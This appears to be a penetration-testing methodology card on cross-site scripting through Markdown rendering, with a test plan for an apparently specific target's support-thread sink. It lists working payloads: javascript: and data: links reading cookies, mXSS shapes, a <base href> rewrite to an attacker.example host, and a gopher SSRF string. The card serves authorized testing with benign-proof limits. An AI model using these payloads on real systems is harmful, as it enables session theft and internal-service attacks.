# XSS in Markdown

`pentesting-web/xss-cross-site-scripting/xss-in-markdown.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/xss-cross-site-scripting/xss-in-markdown.md)

> When attacker Markdown is rendered to HTML, raw-HTML passthrough, javascript:/data: link schemes, image-event syntax abuse, sanitize-before-parse ordering, mutation XSS, <base> rewriting and gopher link fetching all yield XSS (or server-side SSRF).

## Fire when you see (fingerprints)
- User-controlled Markdown rendered to HTML (comments, tickets, profiles, notes, chat, README preview)
- CommonMark parser that permits raw HTML unless explicitly disabled/sanitized
- Client pipeline marked.parse(DOMPurify.sanitize(input)) - sanitize BEFORE parse (unsafe order)
- Nuxt MDC / markdown renderer that allows <base> element
- Server-side markdown renderer that fetches linked resources (supports gopher://)


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* confirm the fingerprint live — `v-markdown`/`igRenderMarkdownBlock` in `www-supportThread.js` (@4688/@4846) = `igSanitizeHtml(value)` → `parser.lexer(markdown)` → `el.innerHTML=html` = **sanitize-BEFORE-parse** (card's unsafe-ordering fingerprint) · *expect:* directive + support-thread render path confirmed on-target · *→* pass: P1 · fail: sink not reachable, stop. (Also flag Nuxt `news.` subdomain for the `<base>`/MDC vector.)
- [P0.2] owned reporter A + second-party/agent V (to prove cross-context render); proxy on; baseline a benign support message end-to-end (submit → stored → rendered in the reading view).

**P1 · Surface mapping**
- [P1.1] support-thread markdown — `/{lang}/user/feedback` `process=user_report` field `message`, rendered via `v-markdown` into the agent/other-party view (primary sink).
- [P1.2] other user-content sinks — product review `action2=submit_review` (`review`, `review_goods[]`, `review_bads[]`, `note_global`) and `/en/feedback/` `process=post` (`nickname`,`post`): do any render through the same markdown/`innerHTML` path, and to whom?
- [P1.3] news (Nuxt) article/reaction content — `<base>` element / MDC fingerprint, only if user-controlled markdown renders there.

**P2 · Detection probes** *(card Detection: inspect the LIVE DOM, never the sanitized string)*
- [P2.1] *do:* submit `<img src=x onerror=...>` / `<script>` raw into `message` · *expect:* tag survives into DOM as an element (not text) = raw-HTML passthrough · *→* pass: P3 · fail: next.
- [P2.2] *do:* staged H6 — alt text `ab` → `a"b`, plus image-event quote-break `![..](<"onerror="...>)` (use Payloads) · *expect:* rendered `alt="a"` + stray `b"`/`onerror` attribute (quote not escaped) = attribute-injection primitive · *→* pass: P3 · fail: next. (recon-proven lead.)
- [P2.3] *do:* link-scheme `[a](javascript:...)` / `data:` (use Payloads) · *expect:* BLOCKED — recon shows `igRenderMarkdownLink` rejects non-`http(s)`/`#` · *→* record clean-negative, do not burn time here.
- [P2.4] *do:* mXSS shapes (svg/math from Payloads) · *expect:* sanitizer-approved tree ≠ live DOM after reparse, yielding `onerror` · *→* pass: P3 · fail: next.
- [P2.5] *do:* `<base href=attacker>` on the Nuxt news sink (Payloads; GHSA-cj6r-rrr9-fg82) · *expect:* a later relative `<script src=/x.js>` resolves to attacker origin · *→* pass: P3 · fail: next.

**P3 · Confirmation**
- [P3.1] *do:* baseline benign (escaped) message vs one-changed-variable payload (the P2 winner), rendered in V's (agent/other-user) context · *expect:* `alert()`/DOM-marker executes in V's session, not A's = stored XSS in another user's context · *→* pass: P4. Floor: benign alert/DOM-marker only.

**P4 · Exploitation ladder**
- [P4.1] benign marker → attribute injection → JS exec in another user's context (one `alert` in V). Stop at marker.
- [P4.2] in-context capability: read a CSRF token / DOM secret from V's page — DEMONSTRATE presence (log length), do NOT exfiltrate real creds (floor); bounded hand-off to xss-information-exfiltration-payload card.

**P5 · Escalation & chaining**
- [P5.1] stored XSS in the agent/support view → session actions as the agent, honest ceiling = whatever that role can do (Related: README main XSS); demonstrate one benign action. Same-origin active-content persistence (Related: roundcube.md) only if CSP permits.
- [P5.2] gopher → SSRF (card Exploitation; Related: SSRF) — N/A for the browser-side `el.innerHTML` support/review render; applies ONLY if a server-side renderer that fetches message links is found (e.g. a notification/preview job). Pivot cond: server-side link fetch confirmed.
- [P5.3] exec confirmed → transport/exfil chain via xss-information-exfiltration-payload card (bounded, benign markers).

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture: submitted markdown source + sanitizer intermediate + final LIVE DOM screenshot + the cross-context render (V sees the marker) + raw req/resp + HAR.
- [P6.2] run the 8-gate; the decisive branch is WHOSE context renders it — another user/agent = High; reporter-only/self = Low. Severity = demonstrated ceiling, not imagined.

**P7 · Write-back**
- record confirmed / refuted / blocked-by-control per sink to this card, engagement memory, and the H6 ledger entry; log `igRenderMarkdownLink` scheme-blocking as a confirmed clean-negative (first-class — stops future link-scheme fires).


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** a clean-context headless browser renders the attacker Markdown through the live pipeline and a benign DOM marker EXECUTES in the reader's (support-agent / other-party V) LIVE DOM (sentinel `window.__x=1` / `console.log`) — judged on the final DOM AFTER sanitize→parse→reparse, NOT on the sanitized string (which can still carry an inert `onerror`). The marker fires in V's context, not the author's = stored XSS in another user's context.
- **Success shapes:** raw-HTML passthrough (`<script>` / `<img onerror>`); `javascript:`/`data:`/`vbscript:` link scheme (case / interstitial-whitespace / `%0a`-newline / HTML-entity / `//comment` bypasses); image-event quote-break `![..](<"onerror="…>)` / `"onload="`; sanitize-BEFORE-parse (`marked.parse(DOMPurify.sanitize(x))` — the parser manufactures HTML the sanitizer never inspected); mutation-XSS namespace-transition shapes (`<svg></p><style>…`, `<math><mtext><table><mglyph><style>…`); `<base href=attacker>` rewriting a later relative `<script src>` to attacker origin (Nuxt MDC GHSA-cj6r-rrr9-fg82). A server-side renderer that FETCHES links (`gopher://` → SSRF) is a different sink, confirmed by the OOB-callback oracle, not this one. Absence of one shape is not a negative for the others.
- **Benign proof (floor):** DOM marker only, never `alert/confirm/prompt`; fire in your OWN second (V) account; an in-context capability (CSRF-token / DOM-secret) is proven by presence/length, not exfiltrated; stop at execution proof.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: stored Markdown XSS executing in another user's (support-agent / other-party) context = High; a session action / ATO that actually lands = Critical; reporter-only / self render = Low. A server-side gopher→internal-service reach is scored as SSRF from its own callback.
- **Fallback:** clean deterministic oracle (live-DOM marker execution, post-reparse).

**Dedup:** per-input · key = each Markdown-rendering sink (route-template + the field + whose render context) — each needs its own parser/sanitizer-ordering fix (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Submit raw HTML <script>/<img onerror> and check if passed to browser unsanitized
- If raw HTML blocked, test link-scheme validation with javascript:/data:/vbscript: destinations
- Treat rendering as interpreter chain: Markdown/extensions -> HTML -> sanitizer -> serialization -> browser sink; capture every intermediate and inspect LIVE DOM, not just the sanitized string
- Compare renderer(markdown), sanitizer(renderedHTML), and sink.innerHTML; enumerate element namespaces, event-handler attrs, resolved href/src in final DOM
- Check for sanitize-before-parse ordering (marked after DOMPurify) which the sanitizer never inspects the final HTML


## Exploitation
- Raw HTML tags: <script>alert(1)</script>, <img src=x onerror=alert(1)>
- Javascript/data/vbscript links in [text](scheme:...) with case/whitespace/newline/entity bypasses
- Image-event syntax abuse: ![..](<"onerror="alert('XSS')>) and onload via quote-breaking the src
- Sanitize-before-parse: Markdown parser runs after the security boundary and manufactures executable HTML DOMPurify never saw
- Mutation XSS: malformed markup + HTML/SVG/MathML namespace transitions + raw-text elements + deep nesting cause browser reparse to differ from sanitizer-approved tree
- Base-URL rewriting: inject <base href=attacker> so later relative <script src=/x.js> loads from attacker origin
- Gopher (server-side renderers only): ![pwn](gopher://127.0.0.1:1337/_GET%20...) sends crafted bytes to internal services = SSRF primitive


## Escalation
- Benign marker -> attribute injection -> JS execution in another user's context (stop at alert()/DOM-marker proof)
- XSS -> read messages/contacts, CSRF-token theft, session actions (demonstrate, do not exfiltrate real creds)
- Service-worker / persistence patterns via same-origin active content (cross-ref Roundcube)
- Gopher link -> internal-service interaction / SSRF chain


## Bypasses
- Case-insensitive JaVaScRiPt:, interstitial whitespace j a v a s c r i p t:, newline %0a, HTML entities : c , URL comment //www.google.com%0Aalert(1)
- data:text/html;base64 payloads
- Quote-breaking inside image ![](<..."onerror="...>) to escape src attribute
- <base> element slips through filters that only cover ordinary href/src props (Nuxt MDC GHSA-cj6r-rrr9-fg82)
- mXSS namespace-transition shapes defeat sanitizers that approve a tree the browser then mutates


## Payloads
```
[a](javascript:prompt(document.cookie))
[a](data:text/html;base64,PHNjcmlwdD5hbGVydCgnWFNTJyk8L3NjcmlwdD4K)
[a](javascript:window.onerror=alert;throw%201) ; [test](javascript://%0d%0aprompt(1))
![Uh oh...](<"onerror="alert('XSS')>) ; ![..](<https://example.com/image.png"onload="alert('XSS')>)
<svg></p><style><a id="</style><img src=x onerror=alert(1)>"></svg> (mXSS)
<math><mtext><table><mglyph><style><img src=x onerror=alert(1)> (mXSS)
<base href="https://attacker.example/"><script src="/xss.js"></script>
![pwn](gopher://127.0.0.1:1337/_GET%20/api/dev%20HTTP/1.1%0D%0AHost:%20127.0.0.1:1337%0D%0Ax-api-key:%20...%0D%0AConnection:%20close%0D%0A%0D%0A)
DOMPurify-bypass div/id/contenteditable autofocus onfocus polyglot (from Clique ångstromCTF 2022)
```


## Tools
- marked + DOMPurify (the vulnerable sanitize-before-parse demo)
- cujanovic/Markdown-XSS-Payloads (fuzzing list)
- makandracards markdown XSS test list


## Notes
- Base-URL chain needs a subsequent relative resource the renderer allows and CSP does not block; watch lazy-loaded scripts/styles/images resolving after base change
- Checking sanitized string for 'onerror' is insufficient - inspect the final DOM
- Browser-only markdown rendering does NOT give gopher/SSRF; only server-side renderers that fetch links
- Floor: benign alert()/DOM-marker proof only, no real credential theft/exfiltration


## Related
- README.md (main XSS page)
- roundcube.md (mail-delivered XSS, service-worker persistence)
- SSRF (gopher primitive)
- DOMPurify Attack Classes & Bypass History
- Nuxt MDC GHSA-cj6r-rrr9-fg82
